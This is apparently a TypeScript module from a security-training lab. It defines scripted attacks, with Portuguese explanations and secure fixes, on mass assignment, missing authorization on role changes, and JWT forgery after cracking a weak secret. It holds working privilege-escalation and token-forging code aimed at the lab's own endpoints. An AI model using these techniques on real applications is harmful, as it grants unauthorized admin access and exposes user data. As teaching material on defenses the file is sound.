import type { AttackScript } from '../../components/ModulePage';
import { call } from '../../lib/api';
import { newAttacker } from '../../lib/attacker';
import { crackSecret, forgeToken } from '../../lib/jwt';
import { JWT_SECRET_WORDLIST } from '../auth/attacks';

interface UserRow {
  email: string;
  role: string;
}

export const adminAttacks: Record<string, AttackScript> = {
  'mass-assignment': {
    explain: {
      vuln: 'A rota de perfil grava todos os campos que chegam, como um ORM fazendo user.update(req.body). Mandar "role": "admin" junto com o nome promove a conta.',
      secure: 'O corpo passa por uma allowlist (z.strictObject com só display_name). Qualquer campo extra devolve 400 e nada é gravado.',
    },
    run: async (mode, log) => {
      const attacker = await newAttacker(mode, log);
      const body = { display_name: 'Pessoa Comum', role: 'admin' };
      log(`PATCH /admin/profile ${JSON.stringify(body)}`);
      const res = await call<{ role?: string; message?: string }>(mode, '/admin/profile', {
        method: 'PATCH',
        token: attacker.token,
        body,
      });
      log(`← ${res.status} ${JSON.stringify(res.body)}`);
      return res.ok && res.body.role === 'admin'
        ? { verdict: 'exploited', summary: 'a conta comum virou admin só editando o perfil.' }
        : { verdict: 'blocked', summary: res.body.message ?? `status ${res.status}` };
    },
  },

  'missing-authz': {
    explain: {
      vuln: 'A rota que muda papéis só confere se a pessoa está logada, e não se ela tem permissão. Qualquer conta se promove (ou rebaixa o admin).',
      secure: 'Cada rota exige uma permissão do RBAC (users:manage), checada no servidor com o papel lido do banco. Conta comum recebe 403, e a tentativa vai para o log.',
    },
    run: async (mode, log) => {
      const attacker = await newAttacker(mode, log);
      log(`POST /admin/users/${attacker.id}/role {"role":"admin"}`);
      const res = await call<{ role?: string; message?: string }>(mode, `/admin/users/${attacker.id}/role`, {
        token: attacker.token,
        body: { role: 'admin' },
      });
      log(`← ${res.status} ${JSON.stringify(res.body)}`);
      return res.ok
        ? { verdict: 'exploited', summary: 'a conta comum se promoveu a admin sozinha.' }
        : { verdict: 'blocked', summary: res.body.message ?? `status ${res.status}` };
    },
  },

  'forged-role': {
    explain: {
      vuln: 'A lista de usuários confere o papel que está DENTRO do token. Com o segredo fraco descoberto, o atacante assina um token com "role": "admin".',
      secure: 'O token forjado falha na assinatura. E mesmo um token válido não carrega o papel: ele é lido do banco a cada requisição.',
    },
    run: async (mode, log) => {
      const attacker = await newAttacker(mode, log);
      const before = await call(mode, '/admin/users', { token: attacker.token });
      log(`GET /admin/users com o token normal → ${before.status}`);

      const secret = (await crackSecret(attacker.token, JWT_SECRET_WORDLIST)) ?? 'secret';
      log(`assinando um token com role = "admin" usando o segredo "${secret}"…`);
      const forged = await forgeToken(attacker.token, secret, { role: 'admin' });

      const res = await call<UserRow[] | { message?: string }>(mode, '/admin/users', { token: forged });
      if (res.ok && Array.isArray(res.body)) {
        log(`← ${res.status}: ${res.body.length} usuários`);
        for (const u of res.body.slice(0, 6)) log(`   ${u.email} (${u.role})`);
        return { verdict: 'exploited', summary: `lista completa de usuários obtida com um token forjado.` };
      }
      log(`← ${res.status} ${JSON.stringify(res.body)}`);
      return { verdict: 'blocked', summary: 'o token forjado foi recusado.' };
    },
  },
};
